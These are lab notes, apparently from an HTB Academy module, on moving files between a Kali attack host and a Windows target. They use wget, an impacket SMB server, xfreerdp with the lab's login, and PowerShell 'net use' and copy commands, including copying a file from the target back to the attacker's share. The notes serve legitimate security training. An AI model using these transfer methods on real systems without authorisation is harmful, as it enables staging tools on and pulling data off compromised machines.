# HTB Academy: Windows File Transfers (Section 2 Lab Notes)

## Overview
- **Module:** File Transfers (Windows File Transfer Methods)
- **My Machine (Attack Host):** Kali Linux (VMware)
- **Target Machine:** Windows Machine (via RDP)
- **Goal:** Download a file from the target web server to Kali, and upload a zip file from Kali to Windows using SMB.

---

## Task 1: Download `flag.txt` Using `wget`

### Goal
Download `flag.txt` from the target website to my Kali Linux machine and read what is inside.

### Steps
1. **Check My VPN IP (`tun0`) and Connection:**
   Check if my Kali machine can reach the target machine.
   ```bash
   ip a show tun0
   ping -c 3 <TARGET_IP>
   ```

2. **Download the File:**
   Use `wget` to download `flag.txt` from the target web server.
   ```bash
   wget http://<TARGET_IP>/flag.txt
   ```

3. **Read the File:**
   Open the file in the terminal to see the text inside.
   ```bash
   cat flag.txt
   ```

---

## Task 2: Upload & Unzip `upload_win.zip` Using SMB

### Goal
Send `upload_win.zip` from Kali (`/home/kali/Pictures`) to the target Windows machine, unzip it, and run `hasher` to get the verification hash.

### Steps

#### Step 1: Prepare File & Start SMB Server (On Kali Linux)
1. Go to the `Pictures` folder and rename the downloaded zip file to `upload.zip` to keep it simple:
   ```bash
   cd /home/kali/Pictures
   mv <DOWNLOADED_FILE>.zip upload.zip
   ```
2. Find my Kali VPN IP (`<ATTACK_IP>`):
   ```bash
   ip a show tun0
   ```
3. Start an SMB server with a username and password so Windows can connect to `/home/kali/Pictures`:
   ```bash
   sudo impacket-smbserver share -smb2support /home/kali/Pictures -user test -password test
   ```

#### Step 2: Connect to Windows via RDP (On Kali Linux)
Open a new terminal tab on Kali and connect to the Windows machine using `xfreerdp`:
```bash
xfreerdp /v:<TARGET_IP> /u:htb-student /p:'HTB_@cademy_stdnt!' /cert:ignore /bpp:16 -wallpaper -themes /size:1280x720 -grab-keyboard
```

#### Step 3: Copy File, Unzip & Get Hash (On Target Windows PowerShell)
Inside the Windows RDP screen, open PowerShell (`PS C:\Users\htb-student>`) and run these commands one by one:
1. Connect my Kali shared folder as `N:` drive on Windows:
   ```powershell
   net use n: \\<ATTACK_IP>\share /user:test test
   ```
2. Copy `upload.zip` from `N:` drive to the current Windows folder:
   ```powershell
   copy n:\upload.zip .
   ```
3. Unzip the file:
   ```powershell
   Expand-Archive upload.zip -DestinationPath . -Force
   ```
4. Run `hasher` on `upload_win.txt` to get the hash:
   ```powershell
   hasher upload_win.txt
   ```

#### Step 4: Practice Uploading Back to Kali & Cleanup (Optional Exercise)
- **Send a file from Windows back to Kali:**
  ```powershell
  copy upload_win.txt n:\
  ```
- **Disconnect the `N:` drive when done:**
  ```powershell
  net use n: /delete
  ```

---

## Important Rules & Lessons Learned
- **Know Where to Run Commands:** Run Linux commands (`impacket-smbserver`, `xfreerdp`, `wget`) on Kali. Run Windows commands (`net use`, `copy`, `Expand-Archive`) inside the Windows RDP terminal.
- **Match Username & Password:** The `-user` and `-password` on Kali (`test` / `test`) must match `/user:test test` on Windows, or it gives `System error 86`.
- **Paste One Line at a Time:** In Windows PowerShell, paste and run one command at a time so it does not show `>>` syntax errors.
